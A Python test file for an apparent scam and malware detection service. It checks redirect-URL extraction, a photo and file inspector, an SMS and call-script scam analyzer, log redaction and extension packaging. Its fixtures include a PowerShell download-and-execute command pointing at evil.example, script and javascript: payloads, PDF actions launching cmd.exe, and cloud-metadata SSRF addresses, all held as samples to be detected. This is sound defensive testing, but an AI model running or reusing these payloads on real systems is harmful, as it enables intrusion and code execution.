"""Phase 4 tests: nested redirects, photo/file inspector, message analyzer, zero-retention security, web app, extension.

Tests named test_api_* use the FastAPI client fixture (tests/conftest.py); all others are plain unit tests.
Files for the inspector are built from raw bytes here (no Pillow needed).
"""
import io
import json
import logging
import re
import struct
import time
import zipfile
import zlib
from pathlib import Path

import pytest

from app import config, triage
from app.analyzers import media_analyzer, message_analyzer
from app.analyzers.url_analyzer import analyze_url, extract_nested_targets
from app.security import install_log_redaction, redact_text

ROOT = Path(__file__).resolve().parent.parent
STATIC = {"expand": False, "check_whois": False, "check_ssl": False}
OWNER = "owner-token-0123456789-abcdef-xyz"


@pytest.fixture(autouse=True)
def _no_ai_env(monkeypatch):
    for name in list(__import__("os").environ):
        if name.startswith("SAFELINK_"):
            monkeypatch.delenv(name, raising=False)

    def forbidden(payload, timeout):
        raise AssertionError("AI must not be called in these tests")
    monkeypatch.setattr(triage, "_call_ai", forbidden)


# ---- byte builders (no imaging library needed) ------------------------------------------------
def chunk(kind: bytes, data: bytes) -> bytes:
    return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data) & 0xFFFFFFFF)


def make_png(w=24, h=24, rgb=(30, 120, 200), text: dict | None = None) -> bytes:
    raw = b"".join(b"\x00" + bytes(rgb) * w for _ in range(h))
    out = b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
    for key, value in (text or {}).items():
        out += chunk(b"tEXt", key.encode() + b"\x00" + value.encode())
    return out + chunk(b"IDAT", zlib.compress(raw)) + chunk(b"IEND", b"")


def make_jpeg(extra_comment: bytes | None = None) -> bytes:
    cv2 = pytest.importorskip("cv2")
    np = pytest.importorskip("numpy")
    ok, buf = cv2.imencode(".jpg", np.full((32, 32, 3), (40, 90, 200), np.uint8))
    data = buf.tobytes()
    if extra_comment is not None:
        data = data[:2] + b"\xff\xfe" + struct.pack(">H", len(extra_comment) + 2) + extra_comment + data[2:]
    return data


def make_gif() -> bytes:
    return (b"GIF89a\x02\x00\x02\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,"
            b"\x00\x00\x00\x00\x02\x00\x02\x00\x00\x02\x02D\x01\x00;")


def make_zip(names: list[str] | dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        items = names.items() if isinstance(names, dict) else [(n, b"x") for n in names]
        for name, data in items:
            z.writestr(name, data)
    return buf.getvalue()


EXE = b"MZ" + b"\x90" * 58 + struct.pack("<I", 64) + b"PE\x00\x00" + b"\x00" * 300
APK = make_zip(["AndroidManifest.xml", "classes.dex", "res/a.png"])
ZIP = make_zip(["hello.txt"])


def inspect(data, name=None, mime=None):
    return media_analyzer.analyze_media(data, name, mime)


def codes(resp):
    return {f.code for f in resp.risk.flags}


def is_malware(resp):
    return resp.triage.scam_category == triage.MALWARE and resp.triage.risk_level.value in ("high", "critical")


# =============================== nested proxy / open-redirect URLs ===============================
NESTED = [
    "https://trusted.example/redirect?url=https://evil.example.org/login",
    "https://proxy.example/go/https://evil.example.org/login",
    "https://example.com/out?u=%68%74%74%70%73%3a%2f%2f%65%76%69%6c%2e%65%78%61%6d%70%6c%65%2e%6f%72%67%2f",
    "https://example.com/r?to=//evil.example.org/a&x=1",
]


@pytest.mark.parametrize("url", NESTED)
def test_nested_redirect_urls_are_extracted_and_flagged(url):
    targets = extract_nested_targets(url)
    assert targets and targets[0].url.startswith("https://evil.example.org")
    scan = analyze_url(url, **STATIC)
    assert "NESTED_REDIRECT_URL" in codes(scan)
    assert scan.triage.scam_category in (triage.REDIRECT, triage.LOOKALIKE)      # fully %-encoded targets read as obfuscation
    assert any("another web address" in f.message for f in scan.risk.flags)


def test_every_listed_parameter_name_is_recognised():
    for name in ("url", "u", "next", "target", "dest", "redir", "redirect", "returnUrl", "goto", "out", "proxy", "to"):
        found = extract_nested_targets(f"https://example.com/x?{name}=https://evil.example.org/")
        assert [t.url for t in found] == ["https://evil.example.org/"], name


def test_any_param_holding_an_absolute_link_counts():
    assert extract_nested_targets("https://example.com/x?whatever=https://evil.example.org/a")


def test_nested_internal_target_gets_internal_address_flag():
    for hidden in ("http://169.254.169.254/latest/meta-data/", "http://10.0.0.5/admin", "http://127.0.0.1:8080/",
                   "http://localhost/admin", "169.254.169.254/latest"):
        scan = analyze_url(f"https://example.com/proxy?url={hidden}", **STATIC)
        assert "INTERNAL_ADDRESS" in codes(scan), hidden
        assert scan.triage.scam_category == triage.INTERNAL
        assert scan.triage.risk_level.value in ("high", "critical")
        assert "hidden inside" in scan.triage.plain_summary and "1930" in " ".join(scan.triage.recommended_actions)


def test_inner_spoofing_and_credential_tokens_are_flagged():
    spoof = analyze_url("https://trusted.example/redirect?url=https://accounts.google.com.security-check.example.net/signin", **STATIC)
    assert {"SUBDOMAIN_BRAND_SPOOF", "NESTED_REDIRECT_URL"} <= codes(spoof)
    assert spoof.triage.scam_category == triage.BRAND_SPOOF and spoof.risk.risk_level.value == "critical"
    pin = analyze_url("https://example.com/go?next=https://pay.example.net/help/support/official-verified-portal/update-upi-pin", **STATIC)
    assert "SENSITIVE_ACTION_TOKEN" in codes(pin)
    assert pin.triage.scam_category == triage.CREDENTIAL


def test_depth_two_and_max_five_targets_are_enforced():
    deep = "https://a.example/r?u=" + "https%3A%2F%2Fb.example%2Fr%3Fu%3Dhttps%253A%252F%252Fc.example%252Fr%253Fu%253Dhttps%25253A%25252F%25252Fd.example%25252F"
    hosts = [t.url for t in extract_nested_targets(deep)]
    assert any("b.example" in h for h in hosts) and any("c.example" in h for h in hosts)
    from urllib.parse import urlsplit
    assert not any(urlsplit(h).hostname == "d.example" for h in hosts)   # depth 3 is not followed
    many = "https://x.example/?" + "&".join(f"u{i}=https://h{i}.example.org/" for i in range(12))
    assert len(extract_nested_targets(many)) == 5


@pytest.mark.parametrize("url", ["https://example.com/login?next=/dashboard", "https://example.com/?page=2&sort=asc",
                                 "https://example.com/a?redirect=/home&lang=en", "https://example.com/?return=dashboard.html",
                                 "https://example.com/docs/http-basics"])
def test_benign_relative_values_are_not_nested_links(url):
    assert extract_nested_targets(url) == []
    scan = analyze_url(url, **STATIC)
    assert "NESTED_REDIRECT_URL" not in codes(scan) and scan.triage.scam_category == triage.SAFE


def test_same_site_nested_link_is_low_noise():
    scan = analyze_url("https://example.com/login?next=https://example.com/dashboard", **STATIC)
    assert scan.risk.risk_level.value == "low" and scan.triage.scam_category == triage.SAFE


def test_nested_extraction_makes_no_network_calls(monkeypatch):
    import socket
    def no_net(*a, **k):
        raise AssertionError("network call during static extraction")
    monkeypatch.setattr(socket, "getaddrinfo", no_net)
    monkeypatch.setattr(socket, "create_connection", no_net)
    analyze_url("https://trusted.example/redirect?url=https://evil.example.org/login", **STATIC)


def test_existing_url_scan_scores_are_unchanged_for_plain_links():
    scan = analyze_url("https://accounts.google.com.security-session-check.example.com/signin/v2/identifier", **STATIC)
    assert scan.risk.risk_score == 75 and scan.risk.risk_level.value == "critical"


# =============================== photo & file inspector ===============================
def test_clean_png_and_jpeg_are_low_risk():
    for data, name, mime in ((make_png(), "photo.png", "image/png"), (make_jpeg(), "photo.jpg", "image/jpeg"), (make_gif(), "a.gif", None)):
        r = inspect(data, name, mime)
        assert r.risk.risk_level.value == "low" and r.triage.scam_category == triage.SAFE, (name, [f.code for f in r.risk.flags])
        assert r.forensics.trailing_bytes == 0 and len(r.sha256) == 64


def test_clean_png_with_normal_metadata_stays_low():
    r = inspect(make_png(text={"Software": "Adobe Photoshop 25", "Title": "Holiday photo", "XML:com.adobe.xmp":
                                '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"/></x:xmpmeta>'}), "p.png")
    assert r.risk.risk_level.value == "low" and not r.forensics.metadata_links


@pytest.mark.parametrize("payload,label", [(EXE, "exe"), (b"MZ" + b"\x00" * 100, "bare MZ"), (APK, "apk zip"), (ZIP, "zip"),
                                           (b"7z\xbc\xaf\x27\x1c" + b"\x00" * 50, "7z"), (b"Rar!\x1a\x07\x00" + b"\x00" * 50, "rar"),
                                           (b"\x7fELF" + b"\x00" * 60, "elf"), (b"<script>alert(1)</script>", "script"),
                                           (b"<html><body onload='x()'>hi</body></html>", "html")])
@pytest.mark.parametrize("name,mime", [("holiday.jpg", "image/jpeg"), ("scan.png", "image/png")])
def test_fake_image_extension_is_flagged_as_malware(payload, label, name, mime):
    r = inspect(payload, name, mime)
    assert "MEDIA_TYPE_MISMATCH" in codes(r), label
    assert is_malware(r), (label, r.triage.scam_category, r.triage.risk_level)
    assert "1930" in " ".join(r.triage.recommended_actions)


def test_fake_extension_message_names_the_real_type():
    r = inspect(EXE, "photo.jpg", "image/jpeg")
    assert "Windows program" in r.triage.plain_summary and ".jpg" in r.triage.plain_summary
    assert r.forensics.detected_type == "exe" and r.forensics.claimed_extension == ".jpg"


def test_honest_exe_is_still_a_program_not_a_picture():
    r = inspect(EXE, "setup.exe")
    assert "EXECUTABLE_FILE" in codes(r) and is_malware(r)


def test_png_with_appended_payloads_after_iend():
    for payload in (b"PK\x03\x04\x14\x00\x00\x00\x08\x00" + b"x" * 40, EXE, b"Rar!\x1a\x07\x00rest", b"7z\xbc\xaf\x27\x1c" + b"1" * 20,
                    b"\n<script>fetch('http://x')</script>"):
        r = inspect(make_png() + payload, "cat.png", "image/png")
        assert "POLYGLOT_APPENDED_PAYLOAD" in codes(r), payload[:6]
        assert is_malware(r) and r.forensics.trailing_bytes > 0


def test_jpeg_with_appended_payload_after_eoi():
    base = make_jpeg()
    assert base.endswith(b"\xff\xd9")
    for payload in (ZIP, EXE):
        r = inspect(base + payload, "cat.jpg", "image/jpeg")
        assert "POLYGLOT_APPENDED_PAYLOAD" in codes(r) and is_malware(r)


def test_gif_and_webp_and_bmp_trailers_are_found():
    cv2 = pytest.importorskip("cv2")
    np = pytest.importorskip("numpy")
    img = np.full((16, 16, 3), 200, np.uint8)
    samples = {"a.gif": make_gif(), "a.bmp": cv2.imencode(".bmp", img)[1].tobytes()}
    ok, webp = cv2.imencode(".webp", img)
    if ok:
        samples["a.webp"] = webp.tobytes()
    for name, data in samples.items():
        assert inspect(data, name).risk.risk_level.value == "low", name
        r = inspect(data + ZIP, name)
        assert "POLYGLOT_APPENDED_PAYLOAD" in codes(r) and is_malware(r), name


def test_jpeg_embedded_thumbnail_eoi_does_not_hide_a_payload():
    """A decoy FFD9 inside a comment segment must not be mistaken for the end of the image."""
    decoy = make_jpeg(extra_comment=b"thumb\xff\xd9more")
    assert inspect(decoy, "a.jpg").risk.risk_level.value == "low"
    assert "POLYGLOT_APPENDED_PAYLOAD" in codes(inspect(decoy + EXE, "a.jpg"))


def test_high_entropy_blob_and_large_trailer_are_flagged_but_small_padding_is_not():
    import os
    r = inspect(make_png() + os.urandom(4096), "a.png")
    assert "HIDDEN_ENCRYPTED_BLOB" in codes(r) and r.triage.risk_level.value in ("high", "critical")
    assert "TRAILING_DATA" in codes(inspect(make_png() + b"A" * 3000, "a.png"))
    assert inspect(make_png() + b"\x00\x00\n", "a.png").risk.risk_level.value == "low"


def test_motion_photo_trailer_is_not_treated_as_malware():
    video = b"\x00\x00\x00\x18ftypmp42\x00\x00\x00\x00mp42isom" + b"\x12\x34\x56" * 400
    r = inspect(make_jpeg() + video, "PXL_motion.jpg")
    assert "POLYGLOT_APPENDED_PAYLOAD" not in codes(r) and r.triage.scam_category == triage.SAFE


def test_payload_hidden_in_jpeg_comment_and_png_chunk():
    r = inspect(make_jpeg(extra_comment=EXE), "a.jpg")
    assert "EMBEDDED_PAYLOAD_IN_METADATA" in codes(r) and is_malware(r)
    png = make_png()
    sneaky = png[:-12] + chunk(b"prVt", ZIP) + png[-12:]
    assert "EMBEDDED_PAYLOAD_IN_METADATA" in codes(inspect(sneaky, "a.png"))


@pytest.mark.parametrize("text", ["javascript:alert(document.cookie)", "powershell -nop -w hidden -c iex(New-Object Net.WebClient)",
                                  "cmd.exe /c start calc", "eval(atob('YWxlcnQoMSk='))", "<script>x()</script>"])
def test_metadata_scripts_are_flagged_without_running_anything(text):
    r = inspect(make_png(text={"Comment": text}), "a.png")
    assert "METADATA_SCRIPT" in codes(r) and is_malware(r)


def test_metadata_base64_command_payload():
    import base64
    blob = base64.b64encode(b"powershell -enc IEX (New-Object Net.WebClient).DownloadString('http://evil.example/p.ps1')" * 2).decode()
    r = inspect(make_png(text={"Comment": blob}), "a.png")
    assert "METADATA_ENCODED_PAYLOAD" in codes(r)
    benign = base64.b64encode(bytes(range(200))).decode()
    assert "METADATA_ENCODED_PAYLOAD" not in codes(inspect(make_png(text={"Comment": benign}), "a.png"))


def test_metadata_links_are_reported_and_checked_but_namespaces_are_ignored():
    r = inspect(make_png(text={"Comment": "see http://evil-kyc-update.xyz/login now http://ns.adobe.com/xap/1.0/"}), "a.png")
    assert r.forensics.metadata_links == ["http://evil-kyc-update.xyz/login"]
    assert "METADATA_LINK" in codes(r)


def test_png_with_malicious_upi_collect_qr_is_a_payment_trap():
    cv2 = pytest.importorskip("cv2")
    if not hasattr(cv2, "QRCodeEncoder"):
        pytest.skip("this OpenCV build cannot encode QR codes")
    uri = "upi://pay?pa=refund.desk@oksbl&pn=SBI%20Refund&am=4999&tn=KYC%20cashback"
    qr = cv2.QRCodeEncoder.create().encode(uri)
    qr = cv2.copyMakeBorder(cv2.resize(qr, None, fx=6, fy=6, interpolation=cv2.INTER_NEAREST), 40, 40, 40, 40, cv2.BORDER_CONSTANT, value=255)
    png = cv2.imencode(".png", qr)[1].tobytes()
    r = inspect(png, "refund-qr.png", "image/png")
    assert r.qr_count == 1 and r.qr_results[0].payload_type == "upi"
    assert r.triage.scam_category == triage.UPI_TRAP and r.triage.risk_level.value == "critical"
    assert "₹4,999.00" in r.triage.plain_summary and "1930" in " ".join(r.triage.recommended_actions)
    # and a malware trailer on the same picture is still caught (the more dangerous finding wins the label)
    both = inspect(png + EXE, "refund-qr.png")
    assert "POLYGLOT_APPENDED_PAYLOAD" in codes(both) and both.qr_count == 1


def test_double_extension_and_rtl_filename_tricks():
    assert "DOUBLE_EXTENSION" in codes(inspect(EXE, "invoice.pdf.exe"))
    assert "FILENAME_SPOOFING" in codes(inspect(EXE, "photo‮gpj.exe"))


def test_apk_and_archive_inspection_reads_the_file_list_only():
    r = inspect(APK, "KYC_update.apk")
    assert "ANDROID_APP_FILE" in codes(r) and is_malware(r) and "AndroidManifest.xml" in r.forensics.archive_entries
    z = inspect(make_zip(["invoice.pdf", "run.exe"]), "docs.zip")
    assert "ARCHIVE_CONTAINS_EXECUTABLE" in codes(z) and is_malware(z)
    macro = inspect(make_zip(["word/document.xml", "word/vbaProject.bin"]), "bill.docx")
    assert "OFFICE_MACRO" in codes(macro)
    assert inspect(ZIP, "notes.zip").risk.risk_level.value == "low"


def test_pdf_active_content():
    clean = b"%PDF-1.4\n1 0 obj<</Type/Catalog>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n"
    assert inspect(clean, "bill.pdf").risk.risk_level.value == "low"
    js = b"%PDF-1.4\n1 0 obj<</Type/Catalog/OpenAction<</S/JavaScript/JS(app.alert(1))>>>>endobj\n%%EOF\n"
    r = inspect(js, "bill.pdf")
    assert "PDF_ACTIVE_CONTENT" in codes(r) and is_malware(r)
    obf = b"%PDF-1.4\n1 0 obj<</Type/Catalog/AA<</O<</S/J#61vaScript/JS(x)>>>>>>endobj\n%%EOF\n"
    assert "PDF_ACTIVE_CONTENT" in codes(inspect(obf, "bill.pdf"))
    assert "PDF_ACTIVE_CONTENT" in codes(inspect(b"%PDF-1.4\n<</Launch<</F(cmd.exe)>>>>\n%%EOF", "a.pdf"))


def test_html_and_svg_attachments():
    login = b"<html><form><input type='password' name='p'></form></html>"
    r = inspect(login, "statement.html")
    assert "HTML_LOGIN_FORM" in codes(r) and r.triage.risk_level.value in ("high", "critical")
    svg = b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>x()</script></svg>'
    assert "ACTIVE_SCRIPT_IN_FILE" in codes(inspect(svg, "logo.svg"))
    assert inspect(b'<svg xmlns="http://www.w3.org/2000/svg"><circle r="4"/></svg>', "logo.svg").risk.risk_level.value == "low"


def test_malformed_and_hostile_inputs_never_crash():
    import os
    junk = [b"\x89PNG\r\n\x1a\n" + os.urandom(300), b"\xff\xd8\xff" + os.urandom(500), b"GIF89a" + os.urandom(100),
            b"RIFF\xff\xff\xff\xffWEBP" + os.urandom(50), b"BM" + os.urandom(100), b"%PDF-1.7" + os.urandom(100),
            b"PK\x03\x04" + b"\xff" * 50, b"\x00" * 1000, b"x"]
    for data in junk:
        r = inspect(data, "x.png")
        assert 0 <= r.risk.risk_score <= 100 and r.triage is not None
    with pytest.raises(ValueError):
        inspect(b"", "a.png")
    with pytest.raises(ValueError):
        inspect(b"0" * (media_analyzer.MAX_MEDIA_BYTES + 1), "a.png")


def test_decompression_bomb_dimensions_are_not_decoded():
    big = make_png(w=2, h=2)
    forged = big.replace(struct.pack(">II", 2, 2), struct.pack(">II", 30000, 30000), 1)
    r = inspect(forged, "bomb.png")
    assert "IMAGE_TOO_LARGE_TO_DECODE" in codes(r) and r.qr_count == 0
    assert media_analyzer.too_many_pixels(forged)


def test_media_analysis_writes_nothing_to_disk(tmp_path, monkeypatch):
    import tempfile
    def forbidden(*a, **k):
        raise AssertionError("media analysis must not create temporary files")
    for fn in ("NamedTemporaryFile", "TemporaryFile", "mkstemp", "mkdtemp", "SpooledTemporaryFile"):
        monkeypatch.setattr(tempfile, fn, forbidden)
    monkeypatch.chdir(tmp_path)
    inspect(make_png() + ZIP, "a.png")
    assert list(tmp_path.iterdir()) == []


# =============================== pasted email / SMS / call scripts ===============================
KYC_SMS = ("Dear SBI customer, your KYC has expired and your account will be blocked today. "
           "Update now at http://sbi-kyc-update.xyz/login or call 9876543210 immediately.")


def test_kyc_callback_sms_extracts_the_link_and_is_high_or_critical():
    r = message_analyzer.analyze_message(KYC_SMS, "sms")
    assert [l.url for l in r.links] == ["http://sbi-kyc-update.xyz/login"]
    assert r.risk.risk_level.value in ("high", "critical") and r.triage.risk_level.value in ("high", "critical")
    assert r.triage.scam_category == triage.OTP_PHISH
    assert {"MSG_KYC_THREAT", "MSG_URGENCY", "MSG_CALLBACK_NUMBER"} <= {t.code for t in r.tactics}
    assert r.phone_numbers == ["9876543210"]
    assert "1930" in " ".join(r.triage.recommended_actions) and "cybercrime.gov.in" in " ".join(r.triage.recommended_actions)
    spans = {(h.kind, KYC_SMS[h.start:h.end]) for h in r.highlights}
    assert ("link", "http://sbi-kyc-update.xyz/login") in spans and ("tactic", "9876543210") in spans


def test_digital_arrest_script():
    text = ("This is an officer from CBI. A parcel booked in your name contains drugs and an arrest warrant is issued. "
            "Stay on this video call and do not tell anyone. Transfer the verification amount to clear your case.")
    r = message_analyzer.analyze_message(text, "call")
    assert r.triage.scam_category == triage.DIGITAL_ARREST and r.risk.risk_level.value in ("high", "critical")
    assert "no real agency" in r.triage.plain_summary.lower() or "No real agency" in r.triage.plain_summary
    assert r.triage.recommended_actions[0].startswith("If this is a live call, hang up")
    assert "1930" in r.triage.recommended_actions[-1]


def test_courier_scam_with_defanged_link():
    r = message_analyzer.analyze_message("Your DHL parcel is held at customs. Pay the redelivery fee at hxxps://dhl-redeliver[.]top/pay", "sms")
    assert r.links and r.links[0].url.startswith("https://dhl-redeliver.top")
    assert r.triage.scam_category == triage.COURIER and r.risk.risk_level.value in ("medium", "high", "critical")


def test_remote_access_and_receive_money_tricks():
    assert message_analyzer.analyze_message("Please install AnyDesk and read me the 9 digit code", "call").triage.scam_category == triage.REMOTE_ACCESS
    t = message_analyzer.analyze_message("Approve the collect request to receive your refund of Rs 5000", "sms")
    assert t.triage.scam_category == triage.UPI_TRAP and "MSG_PAYMENT_TO_RECEIVE" in {x.code for x in t.tactics}


def test_genuine_bank_otp_sms_and_everyday_text_are_not_flagged():
    for text in ("Your OTP is 482913 for the transaction of Rs 250. Do not share this OTP with anyone. - HDFC Bank",
                 "Never share your OTP or PIN with anyone, even bank staff.",
                 "Hey, lunch at 1? Menu is at https://example.com/menu",
                 "Your Swiggy order has been delivered. Rate it in the app."):
        r = message_analyzer.analyze_message(text, "sms")
        assert r.risk.risk_level.value == "low" and r.triage.scam_category == triage.SAFE, text


def test_otp_request_negation_window():
    assert "MSG_OTP_REQUEST" in {t.code for t in message_analyzer.analyze_message("Please share your OTP to continue", "sms").tactics}
    assert "MSG_OTP_REQUEST" not in {t.code for t in message_analyzer.analyze_message("Please do not share your OTP with anyone", "sms").tactics}


def test_upi_link_and_internal_link_inside_a_message():
    r = message_analyzer.analyze_message("Pay upi://pay?pa=refund.desk@oksbl&pn=SBI%20Refund&am=4999&tn=KYC%20refund to get cashback", "whatsapp")
    assert r.triage.scam_category == triage.UPI_TRAP and r.links[0].scam_category == triage.UPI_TRAP
    internal = message_analyzer.analyze_message("open http://192.168.1.1/admin now", "sms")
    assert internal.triage.scam_category == triage.INTERNAL


def test_email_sender_domain_is_checked_and_free_mail_is_not():
    r = message_analyzer.analyze_message("From: SBI Support <alerts@sbi-secure-login.xyz>\nSubject: KYC\nYour KYC is pending, update immediately.", "email")
    assert any(l.url == "sender domain: sbi-secure-login.xyz" for l in r.links)
    assert not message_analyzer.analyze_message("Contact me at someone@gmail.com tomorrow", "email").links


def test_message_limits_and_linear_time_on_hostile_text():
    with pytest.raises(ValueError):
        message_analyzer.analyze_message("x" * (message_analyzer.MAX_TEXT_CHARS + 1))
    with pytest.raises(ValueError):
        message_analyzer.analyze_message("  ")
    started = time.time()
    for hostile in ("a" * 20000, "a-" * 10000, "a." * 10000, "tell me " * 2500, "http://" + "a" * 19000, "kyc " * 5000):
        message_analyzer.analyze_message(hostile)
    assert time.time() - started < 12


# =============================== zero retention: redaction, config ===============================
@pytest.mark.parametrize("raw,secret", [
    ("GET https://shop.example/pay?token=abc123SECRET&u=1 -> 200", "abc123SECRET"),
    ("X-Owner-Token: owner-token-0123456789-abcdef", "owner-token-0123456789"),
    ("headers={'x-api-key': 'key-0123456789-abcdef-xyz'}", "key-0123456789"),
    ("Authorization: Bearer eyJhbGciOi.payload.sig-1234567", "eyJhbGciOi"),
    ("your OTP is 482913 please", "482913"), ("UPI PIN 4821 entered", "4821"), ("482913 is your OTP", "482913"),
    ("password=hunter2 cvv=123", "hunter2"), ("upi://pay?pa=a@ybl&am=500&tn=refund", "pa=a@ybl"),
    ("card 4111 1111 1111 1111", "4111 1111 1111 1111"), ("key " + "A" * 40, "A" * 40),
    ("https://user:pw123@host.example/x", "pw123"),
])
def test_redact_text_masks_secrets(raw, secret):
    out = redact_text(raw)
    assert secret not in out and "redacted" in out


def test_redact_text_keeps_ordinary_log_lines_readable():
    line = "Unhandled error on POST /check/link (RuntimeError)"
    assert redact_text(line) == line


def test_log_records_and_exception_tracebacks_are_redacted():
    install_log_redaction()
    install_log_redaction()                                   # idempotent
    stream = io.StringIO()
    handler = logging.StreamHandler(stream)
    handler.setFormatter(logging.Formatter("%(message)s"))
    log = logging.getLogger("safelink.test.redaction")
    log.addHandler(handler)
    log.setLevel(logging.INFO)
    try:
        log.info("fetching https://x.example/a?session=SECRETSESSION&b=2 with Authorization: Bearer abcdefgh12345678")
        log.warning("otp=998877 for %s", "https://y.example/p?pin=1234")
        try:
            raise RuntimeError("upstream https://z.example/q?apikey=LEAKYKEY failed, X-API-Key: LEAKYKEY2")
        except RuntimeError:
            log.error("boom", exc_info=True)
    finally:
        log.removeHandler(handler)
    text = stream.getvalue()
    for secret in ("SECRETSESSION", "abcdefgh12345678", "998877", "pin=1234", "LEAKYKEY", "LEAKYKEY2"):
        assert secret not in text, secret
    assert "Traceback" in text and "?[redacted]" in text


def test_settings_from_env_validation_and_defaults():
    s = config.Settings.from_env({})
    assert s.env == "local" and s.api_key is None and s.owner_token is None and s.zero_retention is True
    assert s.owner_enabled is False and s.cors_origins == () and s.docs_enabled
    prod = config.Settings.from_env({"SAFELINK_ENV": "staging", "SAFELINK_OWNER_TOKEN": OWNER, "SAFELINK_API_KEY": "k" * 20})
    assert prod.env == "production" and not prod.docs_enabled and prod.owner_enabled
    for bad in ({"SAFELINK_OWNER_TOKEN": "short"}, {"SAFELINK_API_KEY": "short"}, {"SAFELINK_RATE_LIMIT": "abc"},
                {"SAFELINK_RATE_LIMIT": "0"}, {"SAFELINK_CORS_ORIGINS": "*"}, {"SAFELINK_CORS_ORIGINS": "http://a.example/path"}):
        with pytest.raises(config.ConfigError) as err:
            config.Settings.from_env(bad)
        assert "short" not in str(err.value) or "OWNER" in str(err.value) or "API_KEY" in str(err.value)
    ok = config.Settings.from_env({"SAFELINK_CORS_ORIGINS": "http://127.0.0.1:5173, chrome-extension://" + "a" * 32})
    assert len(ok.cors_origins) == 2


def test_settings_repr_never_shows_secrets():
    s = config.Settings(api_key="k" * 20, owner_token=OWNER)
    assert OWNER not in repr(s) and "k" * 20 not in repr(s)


# =============================== triage coverage for the new categories ===============================
def test_new_triage_categories_have_plain_text_and_reporting_lines():
    samples = [message_analyzer.analyze_message(KYC_SMS), inspect(EXE, "photo.jpg"), inspect(make_png() + ZIP, "a.png"),
               message_analyzer.analyze_message("CBI officer: arrest warrant issued, digital arrest, stay on call")]
    for r in samples:
        t = r.triage
        assert t.scam_category in triage.CATEGORIES and t.risk_level.value in ("high", "critical")
        assert 1 <= len(re.findall(r"[.!?](?:\s|$)", t.plain_summary)) <= 3
        assert t.potential_risks and t.recommended_actions
        assert "1930" in t.recommended_actions[-1] and "cybercrime.gov.in" in t.recommended_actions[-1]
        assert not any(j in t.plain_summary.lower() for j in ("ssrf", "punycode", "polyglot", "heuristic", "entropy", "regex"))


def test_ai_triage_never_runs_for_media_or_message_by_default():
    inspect(EXE, "photo.jpg")
    message_analyzer.analyze_message(KYC_SMS)                 # _call_ai raises AssertionError if it is reached


# =============================== packaging: web app and extension files ===============================
def test_web_app_files_exist_and_use_no_inline_script_or_handlers():
    web = ROOT / "app" / "web"
    for name in ("index.html", "styles.css", "app.js", "logo.svg"):
        assert (web / name).is_file(), name
    html = (web / "index.html").read_text(encoding="utf-8")
    assert re.findall(r"<script(?![^>]*\bsrc=)[^>]*>", html) == []          # no inline scripts (CSP: script-src 'self')
    assert not re.search(r"\son[a-z]+\s*=", html) and "style=" not in html
    for needle in ("Link &amp; Proxy Check", "Photo &amp; File Check",
                   "Email, SMS &amp; Call Script", "Technical Forensics"):
        assert needle in html
    assert "Zero-Retention Active (In-Memory Only)" in (web / "app.js").read_text(encoding="utf-8")
    js = (web / "app.js").read_text(encoding="utf-8")
    for endpoint in ("/check/link", "/check/media", "/check/message"):
        assert endpoint in js
    code = re.sub(r"/\*.*?\*/|//[^\n]*", "", js, flags=re.S)                 # comments may mention the rule
    assert not re.search(r"\.(innerHTML|outerHTML)\b|insertAdjacentHTML|document\.write|\beval\(", code)
    css = (web / "styles.css").read_text(encoding="utf-8")
    for token in ("#F8FAFC", "#FFFFFF", "#0F172A", "#0F766E", "#DC2626", "#D97706", "#16A34A"):
        assert token.lower() in css.lower(), token


def test_extension_manifest_is_valid_mv3_and_files_exist():
    ext = ROOT / "extension"
    manifest = json.loads((ext / "manifest.json").read_text(encoding="utf-8"))
    assert manifest["manifest_version"] == 3
    assert manifest["background"]["service_worker"] == "background.js"
    assert manifest["action"]["default_popup"] == "popup.html"
    assert {"storage", "downloads"} <= set(manifest["permissions"])
    assert manifest["host_permissions"] == ["http://127.0.0.1:8000/*"]               # loopback only, no <all_urls>
    assert "<all_urls>" not in json.dumps(manifest["host_permissions"])
    assert "unsafe-eval" not in manifest["content_security_policy"]["extension_pages"]
    referenced = {manifest["background"]["service_worker"], manifest["action"]["default_popup"], *manifest["icons"].values(),
                  *(js for cs in manifest["content_scripts"] for js in cs["js"])}
    for rel in referenced:
        assert (ext / rel).is_file(), rel
    for name in ("popup.css", "popup.js", "README_EXTENSION.md", "icons/icon.svg"):
        assert (ext / name).is_file(), name
    for size, rel in manifest["icons"].items():
        head = (ext / rel).read_bytes()[:24]
        assert head[:8] == b"\x89PNG\r\n\x1a\n" and struct.unpack(">II", head[16:24]) == (int(size), int(size))


def test_extension_source_follows_the_rules_in_the_spec():
    ext = ROOT / "extension"
    bg = (ext / "background.js").read_text(encoding="utf-8")
    assert "http://127.0.0.1:8000" in bg and "/check/link" in bg and "expand: false" in bg
    assert "chrome.downloads.onCreated" in bg and "chrome.storage.session" in bg
    for token in ('"SAFE"', '"WARN"', '"STOP"', "chrome://", "edge://"[:0]) if False else ('"SAFE"', '"WARN"', '"STOP"'):
        assert token in bg
    assert "localhost" in bg and "127.0.0.1" in bg and "http:" in bg
    content = (ext / "content.js").read_text(encoding="utf-8")
    assert "attachShadow" in content and "Go Back Safely" in content and "Open Full Report" in content
    for path in (ext / "popup.js", ext / "content.js", ext / "background.js"):
        text = path.read_text(encoding="utf-8")
        code = re.sub(r"/\*.*?\*/|//[^\n]*", "", text, flags=re.S)
        assert not re.search(r"\beval\(|\.innerHTML\b", code), path.name


# =============================== HTTP API (FastAPI client fixtures) ===============================
def test_api_web_app_is_served_with_strict_headers(client):
    r = client.get("/")
    assert r.status_code == 200 and r.headers["content-type"].startswith("text/html") and "SafeLink" in r.text
    csp = r.headers["content-security-policy"]
    assert "script-src 'self'" in csp and "'unsafe-inline'" not in csp and "frame-ancestors 'none'" in csp
    for path, ctype in (("/styles.css", "text/css"), ("/app.js", "javascript"), ("/logo.svg", "image/svg+xml")):
        resp = client.get(path)
        assert resp.status_code == 200 and ctype in resp.headers["content-type"]
        assert resp.headers["cache-control"] == "no-store"
